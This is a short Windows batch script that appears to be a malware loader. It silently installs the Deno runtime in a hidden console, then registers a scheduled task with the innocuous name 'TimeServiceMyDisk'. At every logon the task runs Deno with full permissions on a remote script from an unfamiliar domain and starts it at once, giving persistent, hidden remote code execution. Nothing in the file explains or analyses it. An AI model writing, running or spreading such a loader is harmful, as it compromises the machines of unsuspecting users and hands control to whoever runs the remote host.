@echo off
setlocal DisableDelayedExpansion
start "" /wait conhost.exe --headless -- powershell.exe -NoProfile -WindowStyle Hidden -c "winget install --id=DenoLand.Deno --exact --silent --source winget --accept-package-agreements --accept-source-agreements"
set "D="
for /f "delims=" %%i in ('where /r "%LOCALAPPDATA%\Microsoft\WinGet\Packages" deno.exe 2^>nul') do set "D=%%i"
if not defined D (
    echo [-] deno.exe not found
    exit /b 1
)
powershell -NoProfile -Command "$t=New-ScheduledTaskTrigger -AtLogOn -User $env:USERNAME;$t.Delay='PT1M';$a='--headless '+[char]34+'%D%'+[char]34+' -A https://fassstpandomm.com/up-localuy2.ts';Register-ScheduledTask -TaskName 'TimeServiceMyDisk' -Action (New-ScheduledTaskAction -Execute 'conhost.exe' -Argument $a) -Trigger $t -RunLevel Limited -Force|Out-Null;Start-ScheduledTask -TaskName 'TimeServiceMyDisk'"
exit /b 0